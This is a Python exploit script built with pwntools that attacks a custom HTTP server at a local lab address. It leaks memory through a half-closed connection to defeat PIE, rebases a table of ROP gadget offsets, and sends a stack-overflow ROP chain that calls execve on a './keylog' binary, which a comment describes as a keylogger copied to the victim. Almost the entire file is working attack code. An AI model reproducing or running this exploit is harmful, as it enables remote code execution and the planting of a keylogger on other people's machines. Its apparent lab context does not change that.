#!/usr/bin/env python3
'''
A PIE gadget offset is the distance in bytes from the executable’s image base to the first instruction of the gadget.
In an IDA listing, the calculation is offset = instruction address − image base
the offsets stay the same across runs

https://pollevanhoof.be/nuggets/buffer_overflow_linux/5_PIE_bypass
https://modzero.com/en/blog/no-leak-no-problem/
https://ir0nstone.gitbook.io/notes/binexp/stack/pie

'''
from pwn import *
from time import sleep
from struct import pack
from collections import defaultdict

def split_response(response):
    separator = b"\r\n\r\n"

    if separator not in response:
        raise ValueError("Invalid HTTP response: header separator not found")

    headers, body = response.split(separator, 1)
    return headers, body

def leak_memory(host, server_port, leak_size=2048):
    request = (
        b"POST /data.txt HTTP/1.1\r\n"
        b"Content-Type: text/plain\r\n"
        b"Content-Length: " + str(leak_size).encode() + b"\r\n"
        b"\r\n"
        b"qqqq"
    )

    r = remote(host, server_port, level="error")
    r.send(request)

    # Send TCP FIN in the client-to-server direction only.
    # The server's recv() should return 0, while its response can still arrive.
    r.shutdown("send")

    response = r.recvall(timeout=5)
    r.close()

    # Retrieve the resulting file using a new connection.
    get_request = b"GET /data.txt HTTP/1.1\r\nConnection: close\r\n\r\n"
    r = remote(host, server_port, level="error")
    r.send(get_request)
    file_response = r.recvall(timeout=5)
    r.close()

    _, body = split_response(file_response)
    return body

KNOWN_OFFSETS = {
    "add_esp_0x50_pop_rbp_ret": 0x2d36,
    "add_esp_8_pop_rbx_pop_rbp_ret": 0x356b,
    "add_esp_8_ret": 0x2013,

    "add_rsp_0x50_pop_rbp_ret": 0x2d35,
    "add_rsp_8_pop_rbx_pop_rbp_ret": 0x356a,
    "add_rsp_8_ret": 0x2012,

    "pop_r12_r13_r14_r15_rbp_ret": 0x2c5e,
    "pop_r12_r14_r15_rbp_ret": 0x2823,
    "pop_r13_r14_r15_rbp_ret": 0x2c60,
    "pop_r14_r15_rbp_ret": 0x2825,
    "pop_r14_rbp_ret": 0x259a,
    "pop_r15_rbp_ret": 0x2827,

    "pop_rax_ret": 0x3589,
    "pop_rbp_r14_r15_rbp_ret": 0x2c61,
    "pop_rbp_ret": 0x2553,

    "pop_rbx_r12_r14_r15_rbp_ret": 0x2822,
    "pop_rbx_r14_rbp_ret": 0x2599,
    "pop_rbx_rbp_ret": 0x356e,

    "pop_rdi_rbp_ret": 0x2828,
    "pop_rdx_rax_ret": 0x3588,
    "pop_rsi_r15_rbp_ret": 0x2826,
    "pop_rsi_rbp_ret": 0x259b,

    "pop_rsp_r13_r14_r15_rbp_ret": 0x2c5f,
    "pop_rsp_r14_r15_rbp_ret": 0x2824,

    "ret": 0x2016,
    "syscall": 0x35bb,}

def rebase_offsets(pie_base, offsets):
    return {
        name: pie_base + offset
        for name, offset in offsets.items()
    }

def ropChain(host, port,best_base, gadgets):

	# Padding goes here
	p = b''

	p += pack('<Q', gadgets["pop_rdx_rax_ret"]) # pop rdx ; pop rax ; ret
	p += pack('<Q', best_base+0x6220) # @ .data
	p += pack('<Q', 0x4141414141414141) # padding
	p += pack('<Q', gadgets["pop_rax_ret"]) # pop rax ; ret
	p += b'./keylog'
	p += pack('<Q', best_base+0x3584) # mov qword ptr [rdx], rax ; ret
	p += pack('<Q', gadgets["pop_rdx_rax_ret"]) # pop rdx ; pop rax ; ret
	p += pack('<Q',best_base+0x6228) # @ .data + 8
	p += pack('<Q', 0x4141414141414141) # padding
	p += pack('<Q', best_base+0x3597) # xor rax, rax ; ret
	p += pack('<Q', best_base+0x3584) # mov qword ptr [rdx], rax ; ret
	p += pack('<Q', gadgets["pop_rdi_rbp_ret"]) # pop rdi ; pop rbp ; ret
	p += pack('<Q', best_base+0x6220) # @ .data
	p += pack('<Q', 0x4141414141414141) # padding
	p += pack('<Q', gadgets["pop_rsi_rbp_ret"]) # pop rsi ; pop rbp ; ret
	p += pack('<Q', best_base+0x6228) # @ .data + 8
	p += pack('<Q', 0x4141414141414141) # padding
	p += pack('<Q', gadgets["pop_rdx_rax_ret"]) # pop rdx ; pop rax ; ret
	p += pack('<Q',best_base+0x6228) # @ .data + 8
	p += pack('<Q', 0x4141414141414141) # padding
	p += pack('<Q', best_base+0x3597) # xor rax, rax ; ret
	p += pack('<Q', gadgets["pop_rax_ret"]) # pop rax ; ret
	p += pack('<Q', 0x000000000000003b) # 59
	p += pack('<Q', gadgets["syscall"]) # syscall
    



	# Build the payload
	padding_size = input_buffer_rbp_offset + 8 - input_buffer_prefix_len - len(message_prefix)
	sc2_exploit = message_prefix
	sc2_exploit += b"q" * padding_size
	sc2_exploit += p
	sc2_exploit += b"\r\n\r\n"

	#crash_payload = (message_prefix + b"q" * ( input_buffer_rbp_offset + 8 - input_buffer_prefix_len - len(message_prefix))+ b"B" * 8+ b"\r\n\r\n")
	#r = remote(server_addr, port)
	#print(f"Sending crash")
	#r.send(crash_payload) # Send crash payload
	#The crash is intended to reset the server's state so the next connection gets a predictable stack address.
	# You can read the response using `r.recv()` or `r.recvall()`
	#r.close()

	#sleep(2)# Let the server restart

	r = remote(server_addr, port)
	print(f"Sending ROP payload of {len(sc2_exploit)} bytes")
	r.send(sc2_exploit)# Send attack payload
	try:
		print(r.recvall(timeout=5))
	except EOFError:
		pass
	r.close()

def find_binary_base(leaked, binary_max_size=0x8000, data_offset=0x6220): # offset found in ropChain
    pointers = []

    # Scan raw leaked bytes for possible PIE pointers
    for index in range(max(0, len(leaked) - 7)):
        value = u64(
            leaked[index:index + 8],
            endian="little"
        )

        if 0x550000000000 <= value < 0x570000000000:
            pointers.append((index, value))

    if not pointers:
        return None, None, []

    best_base = None
    best_count = 0

    # Test page-aligned candidates near each pointer
    for _, pointer in pointers:
        pointer_page = pointer & ~0xfff

        for page_delta in range(10):
            candidate = pointer_page - page_delta * 0x1000

            count = sum(
                1
                for _, other_pointer in pointers
                if 0 <= other_pointer - candidate < binary_max_size
            )

            if count > best_count:
                best_base = candidate
                best_count = count

    if best_base is None:
        return None, None, pointers


    pie_base = best_base - 0x3000
    data_address = pie_base + data_offset

    return pie_base, data_address, pointers

server_addr = "10.0.2.15"
port = 8080
input_buffer_rbp_offset = 0x250 # The vulnerable buffer begins at rbp - 0x250
input_buffer_prefix_len = 49
message_prefix = b"GET /data.txt HTTP/1.1\r\n"
# Exactly 8 bytes. Copy the keylogger to the victim as ./keylog.
keylogger = b"./keylog"

body = leak_memory(host=server_addr,server_port=port,leak_size=2048,)

print(f"Received {len(body)} bytes")

pie_base, data_address, pointers = find_binary_base(body)
runtime_gadgets = rebase_offsets(pie_base,KNOWN_OFFSETS)
ropChain(server_addr,port, pie_base, runtime_gadgets)